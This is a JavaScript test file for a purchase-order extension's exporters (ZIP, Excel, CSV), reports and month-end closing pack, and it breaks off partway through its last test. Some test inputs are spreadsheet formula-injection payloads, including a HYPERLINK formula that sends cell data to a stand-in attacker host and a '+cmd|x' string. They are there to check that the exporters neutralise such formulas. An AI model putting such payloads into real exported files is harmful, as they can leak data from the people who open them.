import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { zip, crc32 } from '../../../extension/lib/zip.js';
import { unzip } from '../helpers/unzip.mjs';
import { buildXlsx, excelDate, columnName, sheetNames, xmlText } from '../../../extension/lib/xlsx.js';
import { buildCsv, csvFormatOf, guardFormula } from '../../../extension/lib/csv.js';
import { reportTable, summaryTable, poTables, poSheetOf, linesHeadOf, LINES_REPORTS, REPORTS } from '../../../extension/lib/reports.js';
import { bookEngine, bookView } from '../../../extension/lib/budget-book.js';
import { linesTable } from '../../../extension/lib/po-lines-export.js';
import { poTable } from '../../../extension/lib/po-text.js';
import { factsOf, totalsOf, yearOverYear, dormantList } from '../../../extension/lib/insights.js';
import { closingPack, closingMonthOf, receiptsIn, missingIn, accrualsIn, receivedAt } from '../../../extension/lib/closing.js';
import { t } from '../../../extension/lib/i18n.js';

// Well-formed XML: one root, every element closed in order, no raw < or & in text or attributes.
function assertWellFormed(xml, where) {
  const body = xml.replace(/^<\?xml[^?]*\?>\s*/, '');
  const stack = [];
  let roots = 0;
  const text = body.replace(/<(\/?)([A-Za-z_][\w:.-]*)((?:\s+[\w:.-]+="[^"<]*")*)\s*(\/?)>/g, (_, close, name, attrs, empty) => {
    if (close) assert.equal(stack.pop(), name, `${where}: </${name}>`);
    else if (!empty) {
      if (!stack.length) roots += 1;
      stack.push(name);
    } else if (!stack.length) roots += 1;
    assert.doesNotMatch(attrs, /&(?!amp;|lt;|gt;|quot;|apos;|#\d+;)/, `${where}: an attribute`);
    return '';
  });
  assert.deepEqual([stack, roots], [[], 1], `${where}: one root, all closed`);
  assert.doesNotMatch(text, /[<>]|&(?!amp;|lt;|gt;|quot;|apos;|#\d+;)/, `${where}: text`);
}

const table = {
  name: 'POs: by [supplier]',
  columns: [{ header: 'PO', type: 'text' }, { header: 'Description', type: 'text' }, { header: 'Amount', type: 'money' }, { header: 'Date', type: 'date' },
    { header: 'Received', type: 'percent' }, { header: 'POs', type: 'int' }],
  rows: [
    ['96301', '<b>R&D</b> "Cloud"\u0001 \uD800', 1234.5, '2024-01-01', 0.375, 3],
    ['96302', '=HYPERLINK("http://x")', -8000, '', null, 0],
  ],
  total: ['Total', '', -6765.5, '', 0.2, 3],
};

describe('exports: ZIP', () => {
  it('writes an archive any unzip reads: names in UTF-8, data deflated or stored, CRCs right', async () => {
    assert.equal(crc32(new TextEncoder().encode('123456789')), 0xcbf43926, 'the standard check value');
    const long = 'PO Boost '.repeat(500);
    const files = unzip(await zip([{ name: 'a.txt', data: long }, { name: 'dossier/é.txt', data: 'x' }, { name: 'empty', data: '' }]));
    assert.deepEqual(files, { 'a.txt': long, 'dossier/é.txt': 'x', empty: '' });
    const stored = await zip([{ name: 'a.txt', data: long }], { compress: false });
    assert.ok(stored.length > long.length, 'stored as it is when asked');
    assert.equal(unzip(stored)['a.txt'], long);
  });
});

describe('exports: Excel', () => {
  it('writes a workbook Excel opens: every part well-formed, one sheet per table, its header kept in view and filtered', async () => {
    const files = unzip(await buildXlsx([table, { ...table, name: 'POs: by [supplier]', total: null }], { title: 'PO Boost & co', date: new Date(Date.UTC(2026, 10, 27, 9)) }));
    assert.deepEqual(Object.keys(files).sort(), ['[Content_Types].xml', '_rels/.rels', 'docProps/app.xml', 'docProps/core.xml', 'xl/_rels/workbook.xml.rels',
      'xl/styles.xml', 'xl/workbook.xml', 'xl/worksheets/sheet1.xml', 'xl/worksheets/sheet2.xml']);
    for (const [name, xml] of Object.entries(files)) assertWellFormed(xml, name);
    assert.match(files['xl/workbook.xml'], /<sheet name="POs by supplier" sheetId="1" r:id="rId1"\/><sheet name="POs by supplier \(2\)" sheetId="2" r:id="rId2"\/>/);
    assert.match(files['xl/workbook.xml'], /<definedName name="_xlnm._FilterDatabase" localSheetId="0" hidden="1">'POs by supplier'!\$A\$1:\$F\$3<\/definedName>/);
    assert.match(files['docProps/core.xml'], /<dc:title>PO Boost &amp; co<\/dc:title>[\s\S]*2026-11-27T09:00:00Z/);
    const sheet = files['xl/worksheets/sheet1.xml'];
    assert.match(sheet, /<pane ySplit="1" topLeftCell="A2" activePane="bottomLeft" state="frozen"\/>/);
    assert.match(sheet, /<autoFilter ref="A1:F3"\/>/);
    assert.match(sheet, /<row r="1"><c r="A1" s="1" t="inlineStr"><is><t>PO<\/t><\/is><\/c>/, 'the header in its own style');
    assert.match(sheet, /<c r="B2" s="2" t="inlineStr"><is><t xml:space="preserve">&lt;b&gt;R&amp;D&lt;\/b&gt; &quot;Cloud&quot; <\/t><\/is><\/c>/, 'escaped; what XML refuses left out');
    assert.match(sheet, /<c r="C2" s="4"><v>1234.5<\/v><\/c><c r="D2" s="12"><v>45292<\/v><\/c><c r="E2" s="10"><v>0.375<\/v><\/c><c r="F2" s="8"><v>3<\/v><\/c>/);
    assert.match(sheet, /<c r="B3" s="2" t="inlineStr"><is><t>=HYPERLINK\(&quot;http:\/\/x&quot;\)<\/t><\/is><\/c>/, 'text, never a formula');
    assert.doesNotMatch(sheet, /<f>|r="D3"|r="E3"/, 'no formula; empty cells left out');
    assert.match(sheet, /<row r="4"><c r="A4" s="3" t="inlineStr"><is><t>Total<\/t><\/is><\/c><c r="C4" s="5"><v>-6765.5<\/v><\/c>/, 'the total in bold');
    assert.doesNotMatch(files['xl/worksheets/sheet2.xml'], /<row r="4">/);
    assert.match(files['xl/styles.xml'], /<numFmt numFmtId="166" formatCode="#,##0\.00#"\/>/, 'quantities: a third decimal when they have one (1.64.1)');
    assert.match(files['xl/styles.xml'], /<cellXfs count="16">(<xf [^>]*\/>){6}<xf numFmtId="166" /, 'the style of a quantity');
  });

  it('counts dates, columns and sheet names as Excel does', () => {
    assert.deepEqual([excelDate('1900-03-01'), excelDate('2024-01-01'), excelDate('2026-11-27T10:00'), excelDate('27/11/2026'), excelDate('')], [61, 45292, 46353, null, null]);
    assert.deepEqual([0, 25, 26, 27, 701, 702].map(columnName), ['A', 'Z', 'AA', 'AB', 'ZZ', 'AAA']);
    assert.deepEqual(sheetNames(["'Quoted'", 'A'.repeat(40), 'a'.repeat(40), '', '***']), ['Quoted', 'A'.repeat(31), `${'a'.repeat(27)} (2)`, 'Sheet', 'Sheet (2)']);
    assert.equal(xmlText('a\u0000b\uFFFEc😀'), 'abc😀');
  });
});

describe('exports: CSV', () => {
  it('opens in a spreadsheet of the reader\'s language, and never runs a formula', () => {
    assert.deepEqual(csvFormatOf('fr'), { separator: ';', decimal: ',' });
    assert.deepEqual(csvFormatOf('en'), { separator: ',', decimal: '.' });
    assert.deepEqual(csvFormatOf('fr', 'tab'), { separator: '\t', decimal: ',' });
    assert.deepEqual(['=1+1', '+33 6', '-x', '@SUM', 'ok', '1-2'].map(guardFormula), ["'=1+1", "'+33 6", "'-x", "'@SUM", 'ok', '1-2']);
    const fr = buildCsv({ ...table, rows: [...table.rows, ['96303', 'Two\r\nlines; "quoted" ', 0.1, 'soon', 1, 2]] }, csvFormatOf('fr'));
    assert.equal(fr, '\uFEFFPO;Description;Amount;Date;Received;POs\r\n'
      + '96301;"<b>R&D</b> ""Cloud""\u0001 \uD800";1234,50;2024-01-01;37,5%;3\r\n'
      + '96302;"\'=HYPERLINK(""http://x"")";-8000,00;;;0\r\n'
      + '96303;"Two\nlines; ""quoted"" ";0,10;soon;100,0%;2\r\n'
      + 'Total;;-6765,50;;20,0%;3\r\n');
    const en = buildCsv({ columns: [{ header: 'Amount', type: 'money' }, { header: 'Note', type: 'text' }], rows: [[1234.5, 'a, b']] }, csvFormatOf('en'));
    assert.equal(en, '\uFEFFAmount,Note\r\n1234.50,"a, b"\r\n');
    // Quantities keep their third decimal (1.64.1: Talentia takes 3).
    const qty = buildCsv({ columns: [{ header: 'Qty', type: 'number' }], rows: [[2.125], [1], [2.5], [-0.75]] }, csvFormatOf('fr'));
    assert.equal(qty, '\uFEFFQty\r\n2,125\r\n1,00\r\n2,50\r\n-0,75\r\n');
  });

  it('a row copied for a spreadsheet never runs a formula either (1.64.1); its amounts stay numbers', () => {
    const order = { number: '96302', description: '=HYPERLINK("https://attacker.example/?d="&A1)', supplierCode: 'F1', supplierName: '+cmd|x',
      department: '@SUM(1)', nature: '-1+1', date: '2026-11-02', amount: -8000, received: 0, invoiced: 0, statusLabel: 'Validé', requester: 'jdoe' };
    const [header, row] = poTable([order], { lang: 'en' }).split('\n');
    assert.equal(header.split('\t').length, 12);
    assert.deepEqual(row.split('\t'), ['96302', '"\'=HYPERLINK(""https://attacker.example/?d=""&A1)"', 'F1', '\'+cmd|x', '\'@SUM(1)', '\'-1+1', '2026-11-02',
      '-8000.00', '0.00', '0.00', 'Validé', 'jdoe']);
  });

  // What a spreadsheet makes of pasted text: cells split at tabs, a cell starting with a quote read as quoted.
  const pasted = (line) => {
    const cells = [];
    for (let i = 0; i <= line.length;) {
      if (line[i] === '"') {
        let cell = '';
        for (i += 1; i < line.length; i += 1) {
          if (line[i] === '"' && line[i + 1] === '"') { cell += '"'; i += 1; } else if (line[i] === '"') break; else cell += line[i];
        }
        cells.push(cell);
        i += 2;
      } else {
        const end = line.indexOf('\t', i) < 0 ? line.length : line.indexOf('\t', i);
        cells.push(line.slice(i, end));
        i = end + 1;
      }
    }
    return cells;
  };

  it('guards a formula after spaces, invisible characters or quotes, and after a line feed (1.64.4)', () => {
    assert.deepEqual([' =1+1', '\u00a0=1+1', '\u200b+1', '\ufeff-1', '\u202e@SUM(1)', '"=1+1"', '  "@x"', "'=1", '\n=1+1', '\nnote', '\tx', '\rx']
      .map(guardFormula), ["' =1+1", "'\u00a0=1+1", "'\u200b+1", "'\ufeff-1", "'\u202e@SUM(1)", '\'"=1+1"', '\'  "@x"', "''=1", "'\n=1+1", "'\nnote", "'\tx", "'\rx"]);
    assert.deepEqual(['ok', '1-2', 'a = b', 'R&D "Cloud"', ' 12', ''].map(guardFormula), ['ok', '1-2', 'a = b', 'R&D "Cloud"', ' 12', ''], 'ordinary text as it is');
    const csv = buildCsv({ columns: [{ header: 'Description', type: 'text' }], rows: [['\r=1+1'], [' =1+1'], ['"=1+1"']] }, csvFormatOf('en'));
    assert.equal(csv, '\uFEFFDescription\r\n"\'\n=1+1"\r\n\' =1+1\r\n"\'""=1+1"""\r\n', 'a CR turned into a line feed is guarded too');
  });

  it('a copied row reads back as written, a quoted formula included (1.64.4)', () => {
    const order = { number: '96303', description: '"=HYPERLINK(""https://x.example/""&H2)"', supplierCode: 'F1', supplierName: 'Licence "Pro"',
      department: '\u200b=1+1', nature: ' @SUM(1)', date: '2026-11-02', amount: -64000, received: 1234.5, invoiced: 0, statusLabel: 'Validé', requester: 'jdoe' };
    const [header, row] = poTable([order], { lang: 'fr' }).split('\n');
    assert.equal(pasted(header).length, 12);
    const cells = pasted(row);
    assert.equal(cells.length, 12);
    assert.deepEqual(cells, ['96303', '\'"=HYPERLINK(""https://x.example/""&H2)"', 'F1', 'Licence "Pro"', '\'\u200b=1+1', '\'@SUM(1)', '2026-11-02',
      '-64000,00', '1234,50', '0,00', 'Validé', 'jdoe'], 'every formula behind an apostrophe; amounts plain numbers');
    assert.equal(row.split('\t')[1], '"\'""=HYPERLINK(""""https://x.example/""""&H2)"""');
    assert.equal(row.split('\t')[7], '-64000,00', 'a negative amount gets no apostrophe');
  });
});

describe('reports', () => {
  const fact = (number, extra) => factsOf({
    company: '999001', number, date: '2026-11-02', status: '2', amount: 1000, received: 0, invoiced: 0, supplierCode: 'F1', supplierName: 'NORTHWIND IT',
    department: 'IT', costCenter: 'C1', mine: true, ...extra,
  });
  const facts = [
    fact('1', { amount: 10000, received: 4000, invoiced: 1000, lastReceipt: '2026-11-20' }),
    fact('2', { amount: 6000, supplierCode: 'F2', supplierName: 'CONTOSO', date: '2026-10-05' }),
    fact('3', { amount: 3000, status: '8', date: '2026-11-07' }),
    fact('4', { amount: 500, received: 500, invoiced: 500 }),
  ];
  const options = { facts, months: ['2026-10', '2026-11'], today: '2026-11-27', lang: 'en' };

  it('keeps each report to its POs, largest or oldest first, with its total', () => {
    const open = reportTable('open', options);
    assert.deepEqual(open.rows.map((r) => [r[0], r[11], r[12]]), [['1', 6000, 0.4], ['2', 6000, 0]], 'still to receive, then newest');
    assert.deepEqual([open.total[9], open.total[11], open.total[12], open.amount], [16000, 12000, 0.25, 12000]);
    assert.deepEqual(reportTable('notInvoiced', options).rows.map((r) => [r[0], r[10]]), [['1', 3000]]);
    assert.deepEqual(reportTable('approval', options).rows.map((r) => [r[0], r[7], r[8]]), [['3', 20, 3000]], 'days waiting since its date');
    const months = reportTable('supplierMonths', options);
    assert.deepEqual(months.columns.slice(3, 5).map((c) => c.header), ['Oct 2026', 'Nov 2026']);
    assert.deepEqual(months.rows, [['NORTHWIND IT', 'F1', 2, '', 10500, 10500], ['CONTOSO', 'F2', 1, 6000, '', 6000]], 'approved POs only; a month without any left empty');
    assert.deepEqual(months.total, ['Total', '', 3, 6000, 10500, 16500], 'the 3 approved POs');
    assert.equal(reportTable('pos', options).rows.length, 4);
  });

  it('a report whose rows are POs has its POs in its rows\' order, for their lines; one adding POs up has none (1.91)', () => {
    const dormant = dormantList([fact('21', { approvedOn: '2026-05-04', amount: 4000, lastReceipt: '2026-06-30' }), ...facts], { today: '2027-01-15', months: 3 });
    const all = { ...options, dormant, facts: [...facts, fact('5', { status: '8', date: '2026-10-01' }),
      fact('31', { date: '2026-01-10', approvedOn: '2026-01-15', status: '3', received: 1000, lastReceipt: '2026-02-14' })] };
    assert.deepEqual(LINES_REPORTS, ['pos', 'open', 'notInvoiced', 'approval', 'dormant', 'leadTimes']);
    for (const id of REPORTS.filter((x) => x !== 'budgets')) {
      const table = reportTable(id, all);
      const sheet = poSheetOf(id, table);
      if (!LINES_REPORTS.includes(id)) {
        assert.equal(sheet, null, `${id}: no lines`);
        continue;
      }
      assert.ok(sheet.rows.length > 0, id);
      assert.deepEqual(sheet.rows.map((r) => r[0]), sheet.poFacts.map((f) => f.number), `${id}: each row its PO`);
    }
    assert.equal(poSheetOf('leadTimes', reportTable('leadTimes', all)).id, 'leadTimesPos', 'lead times: its sheet of POs, not its groups');
    assert.deepEqual(reportTable('approval', all).poFacts.map((f) => f.number), ['5', '3'], 'oldest first, as its rows');

    const sheet = poSheetOf('open', reportTable('open', all));
    const rows = sheet.poFacts.map((f) => ({ key: f.key, o: { company: f.company, number: f.number, description: f.description } }));
    const got = { [sheet.poFacts[0].key]: { lines: [{ id: 'L1', item: 'ITEM-TEST', description: 'Cables', quantity: 2, unit: 'U', unitPrice: 10, amount: 20 },
      { id: 'L2', item: 'ITEM-TEST', description: 'Plugs', quantity: 1, unit: 'U', unitPrice: 5, amount: 5 }] } };
    const lines = linesTable({ name: 'Lines', head: linesHeadOf(sheet.poFacts), rows, linesOf: (r) => got[r.key] || { lines: null, missing: 'notListed' }, t });
    assert.deepEqual(lines.columns.slice(0, 6).map((c) => c.header), ['PO', 'Company', 'Description', 'Supplier', 'State', 'PO date']);
    assert.deepEqual(lines.rows.map((r) => [r[0], r[1], r[6], r[9], r.at(-1)]),
      [['1', '999001', 1, 'Cables', ''], ['1', '999001', 2, 'Plugs', ''], ['2', '999001', '', '', t('xl.missing.notListed')]], 'one row per line; a PO not read says why');
    const csv = linesTable({ name: sheet.name, head: sheet, rows, linesOf: (r) => got[r.key] || { lines: null, missing: 'notListed' }, t });
    assert.deepEqual(csv.columns.slice(0, sheet.columns.length), sheet.columns, 'CSV: the report\'s columns, then the lines\'');
    assert.equal(csv.rows.length, 3);
  });

  it('budget lines: a row per line and year, the POs of each and those of none, their totals the same (1.93)', () => {
    const engine = bookEngine({ book: { v: 1, lines: [{ id: 'BL-1', name: 'Run', costCenter: 'CC-TEST', years: { 2026: { budget: 9000, forecast: 12000 } } }, { id: 'BL-2', years: { 2026: { budget: 5000 } } }] },
      links: { v: 1, pos: { [facts[0].key]: { parts: [{ id: 'BL-1', share: 0.5 }, { id: 'BL-2', share: 0.5 }], at: 1 } } } });
    const table = reportTable('budgets', { ...options, budgets: [bookView(engine, facts, { fy: 2026, today: options.today })] });
    const at = (name) => table.columns.findIndex((c) => c.header === t(`rp.col.${name}`));
    assert.deepEqual(table.rows.map((r) => [r[0], r[at('budget')], r[at('forecast')], r[at('ordered')], r[at('received')], r[at('left')], r[at('orderedOver')]]),
      [['BL-1', 9000, 12000, 5000, 2000, 10000, ''], ['BL-2', 5000, '', 5000, 2000, 3000, '']]);
    const [pos, toLink] = table.more;
    const sum = (x, name) => x.rows.reduce((n, r) => n + (r[x.columns.findIndex((c) => c.header === t(`rp.col.${name}`))] || 0), 0);
    assert.deepEqual([pos.rows.map((r) => [r[0], r[3]]), sum(pos, 'ordered'), sum(pos, 'received')], [[['BL-1', '1'], ['BL-2', '1']], 10000, 4000]);
    assert.deepEqual(toLink.rows.map((r) => r[1]).sort(), ['2', '3', '4']);
    for (const x of [table, pos, toLink]) for (const r of x.rows) assert.equal(r.length, x.columns.length, x.name);

    // Two lines whose rules take the same POs: each row says it, the totals count it once, as the Budgets page does.
    const rule = { dim: 'all', values: [] };
    const shared = bookView(bookEngine({ book: { v: 1, lines: ['BL-1', 'BL-2'].map((id) => ({ id, name: id, rule, years: { 2026: { budget: 50000 } } })) }, links: { v: 1, pos: {} } }),
      facts, { fy: 2026, today: options.today });
    const twice = reportTable('budgets', { ...options, budgets: [shared] });
    const totalOf = (x, name) => x.total[x.columns.findIndex((c) => c.header === t(`rp.col.${name}`))];
    assert.ok(twice.rows.reduce((n, r) => n + r[twice.columns.findIndex((c) => c.header === t('rp.col.ordered'))], 0) > shared.totals.ordered, 'both lines take them');
    assert.deepEqual([totalOf(twice, 'ordered'), totalOf(twice, 'approval'), totalOf(twice, 'received')], [shared.totals.ordered, shared.totals.awaiting, shared.totals.received]);
    assert.deepEqual([totalOf(twice.more[0], 'ordered'), totalOf(twice.more[0], 'approval'), totalOf(twice.more[0], 'received'), totalOf(twice.more[0], 'assumed') || 0],
      [shared.totals.ordered, shared.totals.awaiting, shared.totals.received, shared.totals.assumed]);
  });

  it('year over year by supplier, dormant commitments and lead times (1.66)', () => {
    const before = [
      fact('11', { date: '2025-10-20', amount: 8000 }), fact('12', { date: '2025-11-03', amount: 2000, supplierCode: 'F3', supplierName: 'FABRIKAM', received: 2000 }),
      fact('13', { date: '2025-12-01', amount: 9000 }),
    ];
    const compare = yearOverYear([...facts, ...before], { period: 'fy', today: '2026-11-27' });
    const yoy = reportTable('yoy', { ...options, compare });
    assert.deepEqual(yoy.columns.slice(2, 4).map((c) => c.header), ['Ordered 1 Jan 2026 to 27 Nov 2026', 'Ordered 1 Jan 2025 to 27 Nov 2025']);
    assert.deepEqual(yoy.rows, [['NORTHWIND IT', 'F1', 10500, 8000, 2500, 0.3125], ['CONTOSO', 'F2', 6000, 0, 6000, ''], ['FABRIKAM', 'F3', 0, 2000, -2000, -1]],
      'approved POs to the same day; nothing before: no %');
    assert.deepEqual(yoy.total, ['Total', '', 16500, 10000, 6500, 0.65]);
    assert.deepEqual([yoy.count, yoy.amount, yoy.change], [3, 16500, 0.65]);
    assert.deepEqual([reportTable('yoy', options).rows, reportTable('yoy', options).compare], [[], false], 'nothing to compare with');

    const dormant = dormantList([fact('21', { approvedOn: '2026-05-04', amount: 4000, received: 1000, lastReceipt: '2026-06-30', blocked: true }), ...facts],
      { today: '2027-01-15', months: 3 });
    const dm = reportTable('dormant', { ...options, dormant });
    assert.deepEqual(dm.rows.map((r) => [r[0], r[5], r[6], r[7], r[8], r[9], r[10], r[11]]),
      [['21', '2026-05-04', '2026-06-30', 6, 4000, 1000, 3000, 'Yes'], ['2', '', '', 3, 6000, 0, 6000, '']], 'the longest without receipt first');
    assert.deepEqual([dm.total[7], dm.total[8], dm.total[10], dm.amount, dm.months], ['', 10000, 9000, 9000, 3]);

    const timed = [
      fact('31', { date: '2026-01-10', approvedOn: '2026-01-15', status: '3', received: 1000, lastReceipt: '2026-02-14', department: 'IT', requester: 'jdoe' }),
      fact('32', { date: '2026-02-01', approvedOn: '2026-02-03', firstReceipt: '2026-03-05', lastReceipt: '2026-05-20', received: 500, department: 'OPS', supplierName: 'CONTOSO', supplierCode: 'F2', requester: 'asmith' }),
      fact('33', { date: '2026-03-02', status: '8' }),
    ];
    const lt = reportTable('leadTimes', { ...options, facts: timed });
    assert.deepEqual(lt.rows.map((r) => r.slice(0, 6)), [['All POs', '', 2, 3.5, 3.5, 2], ['Department', 'IT', 1, 5, 5, 1], ['Department', 'OPS', 1, 2, 2, 1],
      ['Supplier', 'CONTOSO', 1, 2, 2, 1], ['Supplier', 'NORTHWIND IT', 1, 5, 5, 1], ['Requester', 'asmith', 1, 2, 2, 1],
      ['Requester', 'jdoe', 1, 5, 5, 1]]);
    assert.deepEqual(lt.rows[0].slice(6), [30, 30, 2, 30, 30, 1], 'to first receipt, to end');
    assert.equal(lt.columns[3].header, 'Creation to approval, median (days)');
    const [pos] = lt.more;
    assert.deepEqual(pos.rows.map((r) => [r[0], r[7], r[8], r[9], ...r.slice(10)]), [['32', '2026-03-05', '', '', 2, 30, ''], ['31', '2026-02-14', 'Received in full', '2026-02-14', 5, 30, 30]]);
  });

  it('a PO\'s lines add up their amounts, never their unit prices (1.64.1)', () => {
    const lines = [{ description: 'A', quantity: 2, unit: 'J', unitPrice: 700, amount: 1400, receivedQuantity: 1, receivedAmount: 700 },
      { description: 'B', quantity: 0.5, unit: 'J', unitPrice: 300.03, amount: 150.02, receivedQuantity: 0, receivedAmount: 0 }];
    const [, table] = poTables({ number: '96301', company: '999001' }, lines);
    const at = (key) => table.columns.findIndex((c) => c.header === t(`rp.col.${key}`));
    assert.deepEqual([table.total[at('unitPrice')], table.total[at('amount')], table.total[at('receivedAmount')]], ['', 1550.02, 700]);
  });

  it('a summary is not filtered: Excel shows it as a list of figures', async () => {
    const summary = summaryTable({ totals: totalsOf(facts), periodText: 'FY 2026', scopeText: 'Mine', madeAt: 'now' });
    assert.deepEqual(summary.rows.find((r) => r[0] === 'Ordered'), ['Ordered', 16500, 3]);
    const files = unzip(await buildXlsx([summary, table]));
    assert.doesNotMatch(files['xl/worksheets/sheet1.xml'], /autoFilter/);
    assert.match(files['xl/worksheets/sheet2.xml'], /autoFilter/);
    assert.doesNotMatch(files['xl/workbook.xml'], /localSheetId="0"/);
  });
});

describe('month-end closing pack (1.66)', () => {
  const fact = (number, extra) => factsOf({
    company: '999001', number, date: '2026-05-02', status: '2', amount: 1000, received: 0, invoiced: 0, supplierCode: 'F1', supplierName: 'NORTHWIND IT',
    department: 'IT', costCenter: 'C1', mine: true, ...extra,
  });
  const facts = [
    fact('1', { amount: 12000, received: 6000, approvedOn: '2026-07-01', firstReceipt: '2026-08-05', lastReceipt: '2026-10-20' }),
    fact('2', { amount: 3000, approvedOn: '2026-09-15', costCenter: 'C2' }),
    fact('3', { amount: 5000, received: 2500, approvedOn: '2026-06-01', firstReceipt: '2026-09-01', lastReceipt: '2026-11-10', costCenter: 'C2' }),
    fact('4', { amount: 900, approvedOn: '2026-06-01' }),
    fact('5', { amount: 800, approvedOn: '2026-10-05', date: '2026-10-01' }),
    fact('6', { amount: 2000, received: 1500, approvedOn: '2026-03-01', closed: true, closedOn: '2026-10-12', lastReceipt: '2026-08-01' }),
    fact('7', { amount: 2000, received: 2000, invoiced: 500, approvedOn: '2026-03-01', lastReceipt: '2026-09-20', status: '3' }),
    fact('8', { amount: 1000, received: 100, approvedOn: '2026-05-01', lastReceipt: '2026-06-15', blocked: true }),
    fact('9', { amount: 600, received: 300, invoiced: 0, approvedOn: '2026-04-01', lastReceipt: '2026-09-25' }),
  ];
  const rm = { v: 1, pos: {
    '999001|1': { got: { '2026-08': { day: '2026-08-05', total: 2000 }, '2026-10': { day: '2026-10-20', total: 6000 } }, nr: {}, none: ['2026-09'] },
    '999001|3': { got: { '2026-09': { day: '2026-09-01', total: 1000 } }, nr: {}, none: ['2026-10'] },
    '999001|4': { got: {}, nr: { '2026-10': 1 }, none: [] },
  } };
  const periods = { '999001|1': { start: '2026-07-01', end: '2026-12-31' }, '999001|3': { start: '2026-06-01', end: '2026-11-30' } };

  it('the month being closed: last month until finance\'s day, then this one', () => {
    assert.deepEqual([closingMonthOf('2026-12-01', 1), closingMonthOf('2026-12-02', 1), closingMonthOf('2026-12-05', 5)], ['2026-11', '2026-12', '2026-11']);
  });

  it('receipts booked and missing, as PO Boost saw them; the accrual estimate by period and pace, never below 0', () => {
    assert.deepEqual(receiptsIn(facts, rm, '2026-10').map((r) => [r.fact.number, r.day, r.then, r.inMonth]), [['1', '2026-10-20', 6000, 4000]], 'October added 4,000 to August\'s 2,000');
    assert.deepEqual(receiptsIn(facts, rm, '2026-09').map((r) => [r.fact.number, r.then, r.inMonth]), [['3', 1000, 1000], ['7', 2000, 2000], ['9', 300, 300]],
      'the first receipt PO Boost knows of: all of it');
    assert.deepEqual(receiptsIn([fact('11', { received: 700, firstReceipt: '2026-08-02', lastReceipt: '2026-09-03' })], null, '2026-09').map((r) => [r.then, r.inMonth]), [[700, null]],
      'a later receipt, nothing seen between: what that month added is not known');
    assert.deepEqual(missingIn(facts, rm, '2026-10', periods).map((m) => m.fact.number), ['2', '3', '5', '9'],
      'approved by the month\'s end, no receipt in it for sure (3: its receipt months say so; 9: its latest is older); not marked not required (4), blocked (8), received (1)');
    assert.deepEqual([receivedAt(facts[2], rm.pos['999001|3'], '2026-10'), receivedAt(facts[0], null, '2026-10'), receivedAt(facts[2], null, '2026-08')], [1000, 6000, 0]);
    const acc = accrualsIn(facts, rm, '2026-10', periods);
    assert.deepEqual(acc.pos.map((p) => [p.fact.number, p.expected, p.received, p.accrual]),
      [['3', 4180.33, 1000, 3180.33], ['1', 8021.74, 6000, 2021.74], ['2', null, 0, null], ['4', null, 0, null], ['5', null, 0, null], ['8', null, 100, null], ['9', null, 300, null]]);
    assert.deepEqual(acc.centres.map((c) => [c.key, c.count, c.accrual, c.noPeriod, c.noPeriodLeft]), [['C2', 2, 3180.33, 1, 3000], ['C1', 5, 2021.74, 4, 2900]]);
    assert.equal(acc.total, 5202.07);
    // A month's end counts its last day: a December PO of 3,100 expects all of it on the 31st.
    const lastDay = accrualsIn([fact('14', { amount: 3100, approvedOn: '2026-12-01' })], null, '2026-12', { '999001|14': { start: '2026-12-01', end: '2026-12-31' } });
    assert.equal(lastDay.total, 3100);
    // Locked by its last receipt: nothing left to accrue from that month on; before it, or still open, accrued.
    const locked = (extra, ym = '2026-10') => accrualsIn([fact('15', { amount: 10000, received: 3000, approvedOn: '2026-06-01', lastReceipt: '2026-10-05', blocked: true, ...extra })],
      null, ym, { '999001|15': { start: '2026-06-01', end: '2026-12-31' } }).pos.length;
    assert.deepEqual([locked({ status: '3' }), locked({ status: '3' }, '2026-09'), locked({ status: '2' })], [0, 1, 1]);
    const ahead = accrualsIn([fact('10', { amount: 1000, received: 900, approvedOn: '2026-06-01', lastReceipt: '2026-10-01' })], null, '2026-10', { '999001|10': { start: '2026-06-01', end: '2026-12-31' } });
    assert.equal(ahead.pos[0].accrual, 0, 'received ahead of time: nothing to accrue');
    const closing = (closedOn) => accrualsIn([fact('12', { amount: 1200, received: 0, approvedOn: '2026-01-01', closed: true, closedOn })], null, '2026-10', {}).pos.length;
    assert.deepEqual([closing('2026-11-02'), closing('2026-10-31'), closing('')], [1, 0, 0], 'closed after the month: still open at its end, accrued');
  });

  it('received in full after the month, its receipts then not seen: listed and counted apart, never dropped without a word', () => {
    const late = fact('13', { amount: 1200, received: 1200, status: '3', approvedOn: '2026-06-01', firstReceipt: '2026-08-05', lastReceipt: '2026-11-04', costCenter: 'C3' });
    const own = { '999001|13': { start: '2026-06-01', end: '2026-12-31' } };
    const acc = accrualsIn([late], null, '2026-10', own);
    assert.deepEqual([acc.pos, acc.total, acc.unknown.map((p) => [p.fact.number, p.received, p.accrual])], [[], 0, [['13', null, null]]]);
    assert.deepEqual(acc.centres.map((c) => [c.key, c.count, c.ordered, c.unknown]), [['C3', 0, 0, 1]]);
    // Seen in full by the month's end, or its month's total seen: known.
    assert.deepEqual(accrualsIn([{ ...late, lastReceipt: '2026-10-30' }], null, '2026-10', own).unknown, []);
    const seen = accrualsIn([late], { v: 1, pos: { '999001|13': { got: { '2026-10': { day: '2026-10-04', total: 500 } }, nr: {}, none: [] } } }, '2026-10', own);
    assert.deepEqual([seen.unknown.length, seen.pos.map((p) => p.received)], [0, [500]]);
    const pack = closingPack({ ym: '2026-10', facts: [late], periods: own, today: '2026-11-27' });
    const table = (id) => pack.tables.find((tb) => tb.id === id);
    assert.deepEqual(table('summary').rows.find((r) => r[0] === t('rp.cl.notKnown.line')), [t('rp.cl.notKnown.line'), 1, '']);
    assert.deepEqual([table('accrualPos').rows[0][9], table('accrualPos').rows[0][11], table('accruals').total[8]], ['', t('rp.cl.notKnownNote'), 1]);
  });

  it('one workbook: its summary, then each part with its POs', () => {
    const pack = closingPack({ ym: '2026-10', facts, rm, periods, today: '2026-11-27', madeAt: 'now', scopeText: 'Mine', monthText: 'October 2026' });
    assert.deepEqual(pack.tables.map((tb) => tb.name), ['Summary', 'Receipts booked', 'Receipts missing', 'Approved', 'Closed', 'Received not invoiced', 'Dormant commitments',
      'Accruals by cost center', 'Accruals by PO']);
    const rows = (name) => pack.tables.find((tb) => tb.name === name).rows;
    assert.deepEqual(rows('Approved').map((r) => [r[0], r[7]]), [['5', '2026-10-05']]);
    assert.deepEqual(rows('Closed').map((r) => [r[0], r[5], r[8]]), [['6', '2026-10-12', 500]]);
    assert.deepEqual(rows('Received not invoiced').map((r) => [r[0], r[9]]), [['1', 6000], ['7', 1500], ['9', 300], ['8', 100]],
      'last received by the month\'s end (not 3); 7 received in full too, 6 closed not');
